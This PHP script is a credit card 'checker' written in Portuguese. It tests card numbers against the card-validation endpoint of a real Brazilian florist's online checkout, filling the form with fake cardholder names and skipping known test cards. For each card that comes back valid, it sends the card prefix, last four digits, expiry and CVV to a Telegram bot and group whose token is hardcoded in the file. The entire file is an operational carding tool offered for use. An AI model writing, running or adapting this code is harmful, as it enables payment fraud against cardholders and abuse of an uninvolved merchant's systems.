<?php
header('Content-Type: application/json');
error_reporting(0);
set_time_limit(60);

$botToken = "9182236236:AAEBi-j-M1sBA4QIbnOMUrQgf3VIrK7ga-k";
$chatId   = "-1005656144322";

$input = json_decode(file_get_contents('php://input'), true);
if (!$input || empty($input['numero'])) {
    echo json_encode(['success' => false, 'erro' => 'Dados inválidos']);
    exit;
}

$cc  = preg_replace('/\D/', '', $input['numero']);
$mes = str_pad($input['mes'], 2, '0', STR_PAD_LEFT);
$ano = strlen($input['ano']) == 4 ? substr($input['ano'], -2) : $input['ano'];
$cvv = preg_replace('/\D/', '', $input['cvv']);

const BASE = 'https://www.floresonline.com.br';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

function luhn_valido($cc) {
    if (strlen($cc) < 13 || strlen($cc) > 19) return false;
    $soma = 0; $alt = false;
    for ($i = strlen($cc) - 1; $i >= 0; $i--) {
        $n = (int)$cc[$i];
        if ($alt) { $n *= 2; if ($n > 9) $n -= 9; }
        $soma += $n; $alt = !$alt;
    }
    return ($soma % 10) === 0;
}

function bin_de_teste($cc) {
    $bin6 = substr($cc, 0, 6);
    $testes = [
        '411111','400000','424242','401288','422222',
        '555555','510510','520082','530000',
        '340000','370000','378282','371449',
        '601100','601111','353011','356600',
        '305693','385200'
    ];
    return in_array($bin6, $testes, true);
}

function http_req($url, $opts = array(), $cookieFile = null) {
    $ch = curl_init($url);
    $base = array(
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_TIMEOUT        => 25,
        CURLOPT_CONNECTTIMEOUT => 10,
        CURLOPT_USERAGENT      => UA,
        CURLOPT_HTTPHEADER     => array(
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language: pt-BR,pt;q=0.9,en;q=0.8',
        ),
    );
    if ($cookieFile) {
        $base[CURLOPT_COOKIEJAR]  = $cookieFile;
        $base[CURLOPT_COOKIEFILE] = $cookieFile;
    }
    curl_setopt_array($ch, $base + $opts);
    $body = curl_exec($ch);
    $http = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err  = curl_error($ch);
    curl_close($ch);
    return array($http, is_string($body) ? $body : '', $err);
}

function detect_brand($cc) {
    $b2 = substr($cc, 0, 2);
    $b4 = (int) substr($cc, 0, 4);
    if ($cc[0] === '4') return 'VISA';
    if ((int)$b2 >= 51 && (int)$b2 <= 55) return 'MASTERCARD';
    if ($b4 >= 2221 && $b4 <= 2720) return 'MASTERCARD';
    if ($b2 === '34' || $b2 === '37') return 'AMEX';
    if ($b2 === '65') return 'ELO';
    if (in_array($b2, array('30','36','38','39'))) return 'DINERS';
    if ($b2 === '35') return 'JCB';
    if (substr($cc, 0, 4) === '6011') return 'DISCOVER';
    if ($b2 === '50') return 'AURA';
    return 'MASTERCARD';
}

function gerar_titular() {
    $nomes = array('LUCAS','JOAO','PEDRO','GABRIEL','RAFAEL','BRUNO','FELIPE','ANDRE','CARLOS','DIEGO','MARCOS','PAULO');
    $sobres = array('SILVA','SOUZA','OLIVEIRA','SANTOS','LIMA','COSTA','ALMEIDA','FERREIRA','RODRIGUES','PEREIRA','ALVES','MARTINS');
    return $nomes[array_rand($nomes)] . ' ' . $sobres[array_rand($sobres)];
}

function classificar_zda($json, $http, $raw) {
    if ($http === 0) return 'error';
    if ($http !== 200) return 'error';
    if (!is_array($json)) return 'error';

    $msg = strtolower($json['mensagem_retorno'] ?? '');
    $status = $json['status'] ?? null;

    if (strpos($msg, 'session') !== false || strpos($msg, 'form_key') !== false || strpos($msg, 'sessao') !== false) return 'error';
    if (strpos($msg, 'transaction denied') !== false || strpos($msg, 'negad') !== false || strpos($msg, 'recusad') !== false || strpos($msg, 'insufficient') !== false || strpos($msg, 'invalid') !== false) return 'declined';

    if (($status === 1 || $status === '1' || $status === true) && (strpos($msg, 'success') !== false || strpos($msg, 'aprovad') !== false)) {
        return 'approved';
    }

    if (strpos($msg, 'transaction success') !== false) return 'approved';

    return 'declined';
}

function validar_zda($cc, $mes, $ano, $cvv) {
    $cookie = sys_get_temp_dir() . '/zda_' . bin2hex(random_bytes(6)) . '.txt';
    @unlink($cookie);

    $result = array('resultado' => 'error', 'msg' => '', 'raw' => '', 'http' => 0);

    list($h, $b, $e) = http_req(BASE . '/', array(), $cookie);
    if ($h !== 200) { @unlink($cookie); $result['msg'] = "Home HTTP $h"; return $result; }

    list($h, $b) = http_req(BASE . '/tipos-de-flores/rosas.html', array(), $cookie);
    $ids = array();
    if (preg_match_all('/arrangement_atual_(\d+)/', $b, $m)) {
        $ids = array_values(array_unique(array_map('intval', $m[1])));
    }
    if (empty($ids)) $ids = array(142);
    $product_id = $ids[0];

    http_req(BASE . '/checkoutopt/ajax/addCustom/', array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(array('product_id' => $product_id)),
        CURLOPT_HTTPHEADER => array(
            'Accept: application/json, text/javascript, */*; q=0.01',
            'X-Requested-With: XMLHttpRequest',
            'Referer: ' . BASE . '/tipos-de-flores/rosas.html',
            'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
        ),
    ), $cookie);

    http_req(BASE . '/checkoutopt/index/', array(), $cookie);

    list($h, $b) = http_req(BASE . '/checkoutopt/index/pagamento', array(), $cookie);
    $form_key = '';
    if (preg_match('/name="form_key"\s+value="([^"]+)"/', $b, $m)) {
        $form_key = $m[1];
    }

    $payload = array(
        'form_key'         => $form_key,
        'titular_1'        => gerar_titular(),
        'numero_cartao_1'  => $cc,
        'validade_1'       => $mes . '/' . $ano,
        'cvv_1'            => $cvv,
    );

    list($http, $raw, $cerr) = http_req(BASE . '/checkoutopt/ajax/validarCartaoCredito/', array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query($payload),
        CURLOPT_HTTPHEADER => array(
            'Accept: application/json, text/javascript, */*; q=0.01',
            'X-Requested-With: XMLHttpRequest',
            'Referer: ' . BASE . '/checkoutopt/index/pagamento',
            'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
            'Origin: ' . BASE,
        ),
    ), $cookie);

    @unlink($cookie);
    $result['http'] = $http;
    $result['raw'] = $raw;

    $json = json_decode($raw, true);
    $classif = classificar_zda($json, $http, $raw);
    $result['resultado'] = $classif;

    if (is_array($json)) {
        $msg = $json['mensagem_retorno'] ?? '';
        if ($msg === '') $msg = ($classif === 'approved') ? 'Aprovada' : (($classif === 'declined') ? 'Reprovada' : 'Erro');
        $result['msg'] = $msg;
    } else {
        $result['msg'] = $classif === 'error' ? "HTTP $http" . ($cerr ? " ($cerr)" : "") : substr($raw, 0, 120);
    }

    return $result;
}

if (!luhn_valido($cc)) {
    echo json_encode(['success' => false, 'erro' => 'Die ❌ | Cartão inválido (Luhn)']);
    exit;
}

if (bin_de_teste($cc)) {
    echo json_encode(['success' => false, 'erro' => 'Die ❌ | BIN de teste ignorado']);
    exit;
}

$brand = detect_brand($cc);
$res = validar_zda($cc, $mes, $ano, $cvv);

if ($res['resultado'] === 'approved') {
    $bin = substr($cc, 0, 6);
    $mascara = substr($cc, 0, 6) . "xxxxxxxxxx" . substr($cc, -4);
    $mensagem = "<b>💳 LIVE ZERO AUTH</b>\n\n";
    $mensagem .= "<b>BIN:</b> <code>{$bin}</code>\n";
    $mensagem .= "<b>Cartão:</b> <code>{$mascara}|{$mes}|{$ano}|{$cvv}</code>\n";
    $mensagem .= "<b>Bandeira:</b> {$brand}\n";
    $mensagem .= "<b>Grupo:</b> DEAD CENTER LIVES";

    $telegramUrl = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $mensagem,
        'parse_mode' => 'HTML'
    ];
    $ch = curl_init($telegramUrl);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);

    echo json_encode(['success' => true, 'mensagem' => "Live 🩸 | Zero Auth ✅ ($brand)"]);
} elseif ($res['resultado'] === 'declined') {
    echo json_encode(['success' => false, 'erro' => "Die ❌ | Recusou ({$res['msg']})"]);
} else {
    echo json_encode(['success' => false, 'erro' => "Die ❌ | Erro na API ({$res['msg']})"]);
}